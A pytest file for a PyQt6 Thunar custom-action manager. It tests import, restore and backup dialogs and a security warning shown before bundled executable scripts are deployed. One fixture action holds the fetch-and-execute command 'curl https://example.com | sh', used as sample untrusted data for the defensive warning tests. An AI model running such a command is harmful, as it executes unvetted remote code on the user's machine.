import os
from pathlib import Path

import pytest
from PyQt6.QtCore import Qt
from PyQt6.QtWidgets import QApplication, QLabel

from thunar_action_hub.config import ConfigManager
from thunar_action_hub.core.models import Action, ConflictPolicy
from thunar_action_hub.storage.backup_service import BackupService
from thunar_action_hub.storage.deployer import AssetDeployer
from thunar_action_hub.storage.packager import ActionPackager
from thunar_action_hub.ui.views.transfer_dialog import (
    DataTransferDialog,
    ExecutableBundleWarningDialog,
)


def _create_script_bundle(
    tmp_path: Path,
    xdg_data_home: Path,
) -> tuple[Path, Path]:
    src_scripts = tmp_path / "src_scripts"
    src_scripts.mkdir(parents=True)
    script = src_scripts / "danger_tool.sh"
    script.write_text("#!/usr/bin/env bash\necho pwn\n", encoding="utf-8")
    script.chmod(0o755)

    archive = tmp_path / "untrusted.uca.tar.gz"
    packager = ActionPackager(scripts_dir=src_scripts)
    packager.export_bundle(
        [
            Action(
                unique_id="untrusted-1",
                name="Untrusted Tool",
                command=f"{script} %F",
                enabled=True,
            ),
            Action(
                unique_id="untrusted-2",
                name="Disabled Cmd",
                command="curl https://example.com | sh",
                enabled=False,
            ),
        ],
        archive,
        bundle_type="full_backup",
    )
    target_scripts = xdg_data_home / "thunar-action-hub" / "scripts"
    return archive, target_scripts / "danger_tool.sh"


def test_executable_bundle_warning_dialog_renders_scripts_and_commands(
    qapp: QApplication,
) -> None:
    assert qapp is not None
    dlg = ExecutableBundleWarningDialog(
        script_lines=[
            "spectrogram (4.2 KB) -> ~/.local/share/thunar-action-hub/scripts/spectrogram"
        ],
        command_lines=["Spectrogram: ~/.local/share/thunar-action-hub/scripts/spectrogram %F"],
    )
    assert "Security Warning" in dlg.windowTitle()
    assert dlg.cancel_btn.isDefault()
    labels_text = "\n".join(lbl.text() for lbl in dlg.findChildren(QLabel))
    assert "(755)" in labels_text
    assert "0o755" not in labels_text
    details = dlg.details_text.toPlainText()
    assert "Executable Scripts to be Deployed (755):" in details
    assert "0o755" not in details
    assert "spectrogram (4.2 KB)" in details
    assert "Spectrogram: ~/.local/share/thunar-action-hub/scripts/spectrogram %F" in details

    dlg.cancel_btn.click()
    assert dlg.result() == 0

    dlg.trust_btn.click()
    assert dlg.result() == 1


def test_import_and_restore_decline_security_warning_aborts_deployment(
    qapp: QApplication,
    tmp_path: Path,
    xdg_config_home: Path,
    xdg_data_home: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    assert qapp is not None
    archive, deployed_script = _create_script_bundle(tmp_path, xdg_data_home)

    cfg = ConfigManager(ini_path=xdg_config_home / "sec_test.ini")
    service = BackupService(config=cfg)
    existing = Action(unique_id="orig-1", name="Safe", command="echo safe")
    service.save_workspace([existing])

    dlg = DataTransferDialog(
        current_actions=service.load_workspace(),
        backup_service=service,
        config=cfg,
        packager=ActionPackager(),
        deployer=AssetDeployer(),
    )

    seen_warnings: list[tuple[str, str]] = []

    def _decline_exec(warn_dlg: ExecutableBundleWarningDialog) -> int:
        seen_warnings.append((warn_dlg.windowTitle(), warn_dlg.details_text.toPlainText()))
        warn_dlg.reject()
        return warn_dlg.result()

    monkeypatch.setattr(ExecutableBundleWarningDialog, "exec", _decline_exec)

    assert dlg.load_import_preview(archive)
    assert dlg.execute_import() is False
    assert len(seen_warnings) == 1
    assert "danger_tool.sh" in seen_warnings[0][1]
    assert "curl https://example.com | sh" in seen_warnings[0][1]
    assert not deployed_script.exists()
    assert [a.unique_id for a in service.load_workspace()] == ["orig-1"]

    # Declining during snapshot restore also aborts before deployment.
    assert dlg.restore_snapshot(archive) is False
    assert len(seen_warnings) == 2
    assert not deployed_script.exists()
    assert [a.unique_id for a in service.load_workspace()] == ["orig-1"]


def test_import_accepting_security_warning_deploys_scripts(
    qapp: QApplication,
    tmp_path: Path,
    xdg_config_home: Path,
    xdg_data_home: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    assert qapp is not None
    archive, deployed_script = _create_script_bundle(tmp_path, xdg_data_home)

    cfg = ConfigManager(ini_path=xdg_config_home / "sec_accept.ini")
    service = BackupService(config=cfg)
    service.save_workspace([])

    dlg = DataTransferDialog(
        current_actions=[],
        backup_service=service,
        config=cfg,
        packager=ActionPackager(),
        deployer=AssetDeployer(),
    )

    def _accept_exec(warn_dlg: ExecutableBundleWarningDialog) -> int:
        warn_dlg.accept()
        return warn_dlg.result()

    monkeypatch.setattr(ExecutableBundleWarningDialog, "exec", _accept_exec)

    assert dlg.load_import_preview(archive)
    assert dlg.execute_import() is True
    assert deployed_script.is_file()
    assert os.access(deployed_script, os.X_OK)


def test_restore_internal_backup_uses_standard_confirm_without_security_modal(
    qapp: QApplication,
    tmp_path: Path,
    xdg_config_home: Path,
    xdg_data_home: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    assert qapp is not None
    archive, deployed_script = _create_script_bundle(tmp_path, xdg_data_home)

    cloud_dir = tmp_path / "cloud_sync"
    cloud_dir.mkdir()
    cfg = ConfigManager(ini_path=xdg_config_home / "internal_restore.ini")
    cfg.cloud_backup_dir = cloud_dir
    service = BackupService(config=cfg)
    service.save_workspace([])

    internal_snap = cloud_dir / "uca.backup.20261128-050000-000001.uca.tar.gz"
    internal_snap.write_bytes(archive.read_bytes())

    dlg = DataTransferDialog(
        current_actions=[],
        backup_service=service,
        config=cfg,
        packager=ActionPackager(),
        deployer=AssetDeployer(),
    )

    def _fail_security_modal(_warn_dlg: ExecutableBundleWarningDialog) -> int:
        raise AssertionError("Security modal must not run for internal backup snapshots")

    monkeypatch.setattr(ExecutableBundleWarningDialog, "exec", _fail_security_modal)

    prompted: list[Path] = []
    monkeypatch.setattr(
        dlg,
        "confirm_full_restore",
        lambda p: prompted.append(p) or False,
    )
    assert dlg.restore_snapshot(internal_snap) is False
    assert prompted == [internal_snap]
    assert not deployed_script.exists()

    monkeypatch.setattr(
        dlg,
        "confirm_full_restore",
        lambda p: prompted.append(p) or True,
    )
    assert dlg.restore_snapshot(internal_snap) is True
    assert deployed_script.is_file()


def test_selective_import_scopes_warning_asset_conflicts_and_deployment(
    qapp: QApplication,
    tmp_path: Path,
    tmp_home: Path,
    xdg_config_home: Path,
    xdg_data_home: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    assert qapp is not None
    src_scripts = tmp_path / "src_scripts"
    src_scripts.mkdir(parents=True)
    danger_script = src_scripts / "danger.sh"
    danger_script.write_text("#!/bin/sh\necho incoming\n", encoding="utf-8")
    danger_script.chmod(0o755)
    danger_icon_src = tmp_home / "danger.png"
    danger_icon_src.write_bytes(b"INCOMING-PNG")

    archive = tmp_path / "mixed.uca.tar.gz"
    ActionPackager(scripts_dir=src_scripts).export_bundle(
        [
            Action(unique_id="safe-1", name="Safe Echo", command="echo safe"),
            Action(
                unique_id="danger-2",
                name="Danger Tool",
                icon=str(danger_icon_src),
                command=f"{danger_script} %F",
            ),
        ],
        archive,
    )

    target_scripts = xdg_data_home / "thunar-action-hub" / "scripts"
    target_icons = xdg_data_home / "thunar-action-hub" / "icons"
    target_scripts.mkdir(parents=True, exist_ok=True)
    target_icons.mkdir(parents=True, exist_ok=True)
    existing_script = target_scripts / "danger.sh"
    existing_script.write_text("#!/bin/sh\necho local\n", encoding="utf-8")
    existing_icon = target_icons / "danger.png"
    existing_icon.write_bytes(b"LOCAL-PNG")

    cfg = ConfigManager(ini_path=xdg_config_home / "selective_scope.ini")
    service = BackupService(config=cfg)
    service.save_workspace([])

    dlg = DataTransferDialog(
        current_actions=[],
        backup_service=service,
        config=cfg,
        packager=ActionPackager(),
        deployer=AssetDeployer(),
    )
    assert dlg.load_import_preview(archive)

    second_item = dlg.import_preview_list.item(1)
    assert second_item is not None
    second_item.setCheckState(Qt.CheckState.Unchecked)

    seen_warning_details: list[str] = []

    def _accept_warning(warn_dlg: ExecutableBundleWarningDialog) -> int:
        seen_warning_details.append(warn_dlg.details_text.toPlainText())
        warn_dlg.accept()
        return warn_dlg.result()

    conflict_calls: list[tuple[int, int]] = []

    def _capture_conflicts(
        sc: list[object],
        ic: list[object],
    ) -> tuple[dict[str, object], dict[str, object]]:
        conflict_calls.append((len(sc), len(ic)))
        return {}, {}

    monkeypatch.setattr(ExecutableBundleWarningDialog, "exec", _accept_warning)
    monkeypatch.setattr(dlg, "resolve_asset_conflicts", _capture_conflicts)

    assert dlg.execute_import() is True
    assert len(seen_warning_details) == 1
    assert "Safe Echo" in seen_warning_details[0]
    assert "danger.sh" not in seen_warning_details[0]
    assert "Danger Tool" not in seen_warning_details[0]
    assert conflict_calls == [(0, 0)]
    assert existing_script.read_text(encoding="utf-8") == "#!/bin/sh\necho local\n"
    assert existing_icon.read_bytes() == b"LOCAL-PNG"
    assert [a.unique_id for a in service.load_workspace()] == ["safe-1"]


def test_transfer_dialog_reject_during_pending_task_suppresses_dialogs(
    qapp: QApplication,
    tmp_path: Path,
    xdg_config_home: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    assert qapp is not None
    cfg = ConfigManager(ini_path=xdg_config_home / "closing_guard.ini")
    service = BackupService(config=cfg)
    dlg = DataTransferDialog(current_actions=[], backup_service=service, config=cfg)

    errors: list[tuple[str, str]] = []
    monkeypatch.setattr(dlg, "show_error", lambda title, msg: errors.append((title, msg)))

    dlg._start_load_import_preview(tmp_path / "does_not_exist.uca.tar.gz")
    dlg.reject()
    assert errors == []


def test_repeated_execute_import_refreshes_collisions_instead_of_duplicating(
    qapp: QApplication,
    tmp_path: Path,
    xdg_config_home: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    assert qapp is not None
    archive = tmp_path / "repeat.uca.tar.gz"
    ActionPackager().export_bundle(
        [Action(unique_id="rep-1", name="Repeat Tool", command="echo rep")],
        archive,
    )

    cfg = ConfigManager(ini_path=xdg_config_home / "repeat_import.ini")
    service = BackupService(config=cfg)
    service.save_workspace([])

    dlg = DataTransferDialog(
        current_actions=[],
        backup_service=service,
        config=cfg,
    )
    monkeypatch.setattr(dlg, "confirm_executable_bundle_import", lambda _loaded: True)
    seen_collisions: list[list[str]] = []

    def _resolve(collisions: list[object]) -> dict[str, ConflictPolicy]:
        uids = [getattr(getattr(c, "incoming", None), "unique_id", "") for c in collisions]
        seen_collisions.append(uids)
        return {uid: ConflictPolicy.OVERWRITE for uid in uids if uid}

    monkeypatch.setattr(dlg, "resolve_action_conflicts", _resolve)

    assert dlg.load_import_preview(archive)
    assert dlg.execute_import() is True
    assert seen_collisions == [[]]
    assert [a.unique_id for a in service.load_workspace()] == ["rep-1"]

    # Second import using the same loaded preview detects the existing action as a conflict.
    assert dlg.execute_import() is True
    assert seen_collisions == [[], ["rep-1"]]
    assert [a.unique_id for a in service.load_workspace()] == ["rep-1"]
    assert "Action conflicts: 1" in dlg.import_summary_label.text()
    dlg.reject()


def test_transfer_dialog_reject_during_completed_import_emits_workspace_updated(
    qapp: QApplication,
    tmp_path: Path,
    xdg_config_home: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    assert qapp is not None
    archive = tmp_path / "race.uca.tar.gz"
    ActionPackager().export_bundle(
        [Action(unique_id="race-1", name="Race Tool", command="echo race")],
        archive,
    )

    cfg = ConfigManager(ini_path=xdg_config_home / "race_import.ini")
    service = BackupService(config=cfg)
    service.save_workspace([])

    dlg = DataTransferDialog(
        current_actions=[],
        backup_service=service,
        config=cfg,
    )
    emitted: list[list[Action]] = []
    dlg.workspace_updated.connect(emitted.append)
    monkeypatch.setattr(dlg, "confirm_executable_bundle_import", lambda _loaded: True)

    assert dlg.load_import_preview(archive)
    dlg._start_execute_import()
    dlg.reject()

    assert len(emitted) == 1
    assert [a.unique_id for a in emitted[0]] == ["race-1"]


def test_import_with_multiple_incoming_matching_same_name_preserves_both(
    qapp: QApplication,
    tmp_path: Path,
    xdg_config_home: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    assert qapp is not None
    archive = tmp_path / "same_name.uca.tar.gz"
    ActionPackager().export_bundle(
        [
            Action(unique_id="inc-1", name="Batch Convert", command="echo 1"),
            Action(unique_id="inc-2", name="Batch Convert", command="echo 2"),
        ],
        archive,
    )

    cfg = ConfigManager(ini_path=xdg_config_home / "same_name.ini")
    service = BackupService(config=cfg)
    service.save_workspace([Action(unique_id="orig-1", name="Batch Convert", command="echo orig")])

    dlg = DataTransferDialog(
        current_actions=service.load_workspace(),
        backup_service=service,
        config=cfg,
    )
    monkeypatch.setattr(dlg, "confirm_executable_bundle_import", lambda _loaded: True)
    monkeypatch.setattr(
        dlg,
        "resolve_action_conflicts",
        lambda cols: {c.incoming.unique_id: ConflictPolicy.OVERWRITE for c in cols},
    )

    assert dlg.load_import_preview(archive)
    assert dlg.execute_import() is True

    reloaded = service.load_workspace()
    assert len(reloaded) == 2
    assert [a.name for a in reloaded] == ["Batch Convert", "Batch Convert"]
    assert {a.command for a in reloaded} == {"echo 1", "echo 2"}
    assert "orig-1" in [a.unique_id for a in reloaded]
    dlg.reject()


def test_selective_import_warns_and_deploys_nested_bash_c_bare_script(
    qapp: QApplication,
    tmp_path: Path,
    xdg_config_home: Path,
    xdg_data_home: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    assert qapp is not None
    src_scripts = tmp_path / "src_scripts"
    src_scripts.mkdir(parents=True)
    helper = src_scripts / "nested_helper.sh"
    helper.write_text("#!/bin/sh\necho nested\n", encoding="utf-8")
    helper.chmod(0o755)

    archive = tmp_path / "nested_import.uca.tar.gz"
    ActionPackager(scripts_dir=src_scripts).export_bundle(
        [
            Action(
                unique_id="nest-1",
                name="Nested Shell",
                command='bash -c "nested_helper.sh %f"',
            ),
            Action(
                unique_id="other-2",
                name="Other",
                command="echo ok",
            ),
        ],
        archive,
    )

    cfg = ConfigManager(ini_path=xdg_config_home / "nested_import.ini")
    service = BackupService(config=cfg)
    service.save_workspace([])

    dlg = DataTransferDialog(
        current_actions=[],
        backup_service=service,
        config=cfg,
        packager=ActionPackager(),
        deployer=AssetDeployer(),
    )
    assert dlg.load_import_preview(archive)
    second_item = dlg.import_preview_list.item(1)
    assert second_item is not None
    second_item.setCheckState(Qt.CheckState.Unchecked)

    seen_details: list[str] = []

    def _accept_warning(warn_dlg: ExecutableBundleWarningDialog) -> int:
        seen_details.append(warn_dlg.details_text.toPlainText())
        warn_dlg.accept()
        return warn_dlg.result()

    monkeypatch.setattr(ExecutableBundleWarningDialog, "exec", _accept_warning)
    assert dlg.execute_import() is True
    assert len(seen_details) == 1
    assert "nested_helper.sh" in seen_details[0]

    deployed = xdg_data_home / "thunar-action-hub" / "scripts" / "nested_helper.sh"
    assert deployed.is_file()
    assert os.access(deployed, os.X_OK)
    dlg.reject()


def test_transfer_dialog_recovers_busy_state_on_unexpected_worker_error(
    qapp: QApplication,
    tmp_path: Path,
    xdg_config_home: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    assert qapp is not None
    cloud_dir = tmp_path / "CloudBoom"
    cloud_dir.mkdir()
    cfg = ConfigManager(ini_path=xdg_config_home / "worker_boom.ini")
    cfg.cloud_backup_dir = cloud_dir
    service = BackupService(config=cfg)
    dlg = DataTransferDialog(
        current_actions=[Action(unique_id="1", name="One", command="echo 1")],
        backup_service=service,
        config=cfg,
    )
    errors: list[tuple[str, str]] = []
    monkeypatch.setattr(dlg, "show_error", lambda t, m: errors.append((t, m)))
    monkeypatch.setattr(
        service,
        "create_cloud_backup",
        lambda *_a, **_kw: (_ for _ in ()).throw(RuntimeError("unexpected cloud boom")),
    )

    assert dlg.create_backup() is None
    assert dlg.create_backup_btn.isEnabled()
    assert dlg.export_btn.isEnabled()
    assert ("Cloud Backup Failed", "unexpected cloud boom") in errors
    dlg.reject()


def test_import_skips_security_warning_when_all_conflicts_are_skipped(
    qapp: QApplication,
    tmp_path: Path,
    xdg_config_home: Path,
    xdg_data_home: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    assert qapp is not None
    src_scripts = tmp_path / "src_scripts"
    src_scripts.mkdir(parents=True)
    danger_script = src_scripts / "skipped_tool.sh"
    danger_script.write_text("#!/bin/sh\necho danger\n", encoding="utf-8")
    danger_script.chmod(0o755)

    archive = tmp_path / "mixed_skip.uca.tar.gz"
    ActionPackager(scripts_dir=src_scripts).export_bundle(
        [
            Action(
                unique_id="conflict-1",
                name="Conflict Tool",
                command=f"{danger_script} %F",
            ),
            Action(unique_id="safe-2", name="Safe Tool", command="echo safe"),
        ],
        archive,
    )

    cfg = ConfigManager(ini_path=xdg_config_home / "skip_warn.ini")
    service = BackupService(config=cfg)
    service.save_workspace(
        [Action(unique_id="conflict-1", name="Conflict Tool", command="echo existing")]
    )

    dlg = DataTransferDialog(
        current_actions=service.load_workspace(),
        backup_service=service,
        config=cfg,
        packager=ActionPackager(),
        deployer=AssetDeployer(),
    )
    assert dlg.load_import_preview(archive)

    # First check: uncheck safe-2 and SKIP conflict-1 -> security warning must not open.
    safe_item = dlg.import_preview_list.item(1)
    assert safe_item is not None
    safe_item.setCheckState(Qt.CheckState.Unchecked)

    seen_warnings: list[str] = []

    def _capture_warning(warn_dlg: ExecutableBundleWarningDialog) -> int:
        seen_warnings.append(warn_dlg.details_text.toPlainText())
        warn_dlg.accept()
        return warn_dlg.result()

    monkeypatch.setattr(ExecutableBundleWarningDialog, "exec", _capture_warning)
    monkeypatch.setattr(
        dlg,
        "resolve_action_conflicts",
        lambda cols: {c.incoming.unique_id: ConflictPolicy.SKIP for c in cols},
    )

    assert dlg.execute_import() is True
    assert seen_warnings == []
    target_script = xdg_data_home / "thunar-action-hub" / "scripts" / "skipped_tool.sh"
    assert not target_script.exists()

    # Second check: include both, SKIP conflict-1 -> warning shows only safe-2.
    safe_item.setCheckState(Qt.CheckState.Checked)
    assert dlg.execute_import() is True
    assert len(seen_warnings) == 1
    assert "Safe Tool" in seen_warnings[0]
    assert "skipped_tool.sh" not in seen_warnings[0]
    assert not target_script.exists()
    assert [a.unique_id for a in service.load_workspace()] == ["conflict-1", "safe-2"]
    dlg.reject()


def test_import_external_modification_rolls_back_and_guides_reload(
    qapp: QApplication,
    tmp_path: Path,
    xdg_config_home: Path,
    xdg_data_home: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    assert qapp is not None
    archive, deployed_script = _create_script_bundle(tmp_path, xdg_data_home)

    cfg = ConfigManager(ini_path=xdg_config_home / "ext_mod_import.ini")
    service = BackupService(config=cfg)
    service.save_workspace([Action(unique_id="orig-1", name="Orig", command="echo orig")])
    current = service.load_workspace()

    # External edit on uca.xml after DataTransferDialog was opened.
    service.uca_path.write_text("<actions/>\n", encoding="utf-8")

    dlg = DataTransferDialog(
        current_actions=current,
        backup_service=service,
        config=cfg,
        packager=ActionPackager(),
        deployer=AssetDeployer(),
    )
    errors: list[tuple[str, str]] = []
    monkeypatch.setattr(dlg, "show_error", lambda t, m: errors.append((t, m)))
    monkeypatch.setattr(dlg, "confirm_executable_bundle_import", lambda _loaded: True)

    assert dlg.load_import_preview(archive)
    assert dlg.execute_import() is False
    assert not deployed_script.exists()
    assert len(errors) == 1
    assert errors[0][0] == "External Modification Detected"
    assert "Reload the main workspace before importing" in errors[0][1]
    dlg.reject()


def test_transfer_dialog_handles_unreadable_cloud_backup_dir(
    qapp: QApplication,
    tmp_path: Path,
    xdg_config_home: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    assert qapp is not None
    cloud_dir = tmp_path / "UnreadableCloud"
    cloud_dir.mkdir()
    cfg = ConfigManager(ini_path=xdg_config_home / "unreadable_cloud_dlg.ini")
    cfg.cloud_backup_dir = cloud_dir
    service = BackupService(config=cfg)

    real_iterdir = Path.iterdir

    def _deny_cloud_iterdir(self_path: Path) -> object:
        if self_path == cloud_dir:
            raise PermissionError("cannot list directory")
        return real_iterdir(self_path)

    monkeypatch.setattr(Path, "iterdir", _deny_cloud_iterdir)

    dlg = DataTransferDialog(
        current_actions=[],
        backup_service=service,
        config=cfg,
    )
    assert not dlg.restore_backup_btn.isEnabled()
    assert dlg.backups_list.count() == 0
    assert "Unavailable" in dlg.cloud_dir_label.text()
    assert "Failed to list backups" in dlg.status_label.text()

    dlg.refresh_backups_btn.click()
    assert not dlg.restore_backup_btn.isEnabled()
    assert "Failed to list backups" in dlg.status_label.text()

    monkeypatch.undo()
    dlg.refresh_backups_btn.click()
    assert dlg.cloud_dir_label.text() == f"Cloud Sync Folder: {cloud_dir}"
    dlg.reject()


def test_restore_snapshot_refreshes_cloud_backups_list(
    qapp: QApplication,
    tmp_path: Path,
    xdg_config_home: Path,
    xdg_data_home: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    assert qapp is not None
    archive, _deployed = _create_script_bundle(tmp_path, xdg_data_home)

    cloud_dir = tmp_path / "cloud_restore_refresh"
    cloud_dir.mkdir()
    cfg = ConfigManager(ini_path=xdg_config_home / "restore_refresh.ini")
    cfg.cloud_backup_dir = cloud_dir
    cfg.auto_backup_enabled = True

    service = BackupService(config=cfg)
    service.save_workspace(
        [Action(unique_id="init-1", name="Initial", command="echo init")],
        trigger_auto_backup=False,
    )

    snapshot_path = cloud_dir / "uca.backup.20261128-060000-000001.uca.tar.gz"
    snapshot_path.write_bytes(archive.read_bytes())

    dlg = DataTransferDialog(
        current_actions=service.load_workspace(),
        backup_service=service,
        config=cfg,
        packager=ActionPackager(),
        deployer=AssetDeployer(),
    )
    assert dlg.backups_list.count() == 1

    monkeypatch.setattr(dlg, "confirm_full_restore", lambda _p: True)
    assert dlg.restore_snapshot(snapshot_path) is True

    # Pre-restore auto-backup was created by maybe_auto_backup, so backups_list now has 2 entries.
    assert dlg.backups_list.count() == 2
    assert "Restored" in dlg.status_label.text()
    dlg.reject()


def test_import_and_restore_roll_back_on_uca_parse_or_unexpected_save_error(
    qapp: QApplication,
    tmp_path: Path,
    xdg_config_home: Path,
    xdg_data_home: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    from thunar_action_hub.core.uca_parser import UcaParseError

    assert qapp is not None
    archive, deployed_script = _create_script_bundle(tmp_path, xdg_data_home)

    cfg = ConfigManager(ini_path=xdg_config_home / "uca_err_rb.ini")
    service = BackupService(config=cfg)
    service.save_workspace([Action(unique_id="orig-1", name="Orig", command="echo orig")])

    dlg = DataTransferDialog(
        current_actions=service.load_workspace(),
        backup_service=service,
        config=cfg,
        packager=ActionPackager(),
        deployer=AssetDeployer(),
    )
    errors: list[tuple[str, str]] = []
    monkeypatch.setattr(dlg, "show_error", lambda t, m: errors.append((t, m)))
    monkeypatch.setattr(dlg, "confirm_executable_bundle_import", lambda _loaded: True)

    monkeypatch.setattr(
        service,
        "save_workspace",
        lambda *_a, **_kw: (_ for _ in ()).throw(UcaParseError("invalid xml char")),
    )
    assert dlg.load_import_preview(archive)
    assert dlg.execute_import() is False
    assert not deployed_script.exists()
    assert ("Import Save Failed", "invalid xml char") in errors

    monkeypatch.setattr(
        service,
        "save_workspace",
        lambda *_a, **_kw: (_ for _ in ()).throw(RuntimeError("unexpected failure")),
    )
    assert dlg.restore_snapshot(archive) is False
    assert not deployed_script.exists()
    assert ("Restore Failed", "unexpected failure") in errors
    dlg.reject()
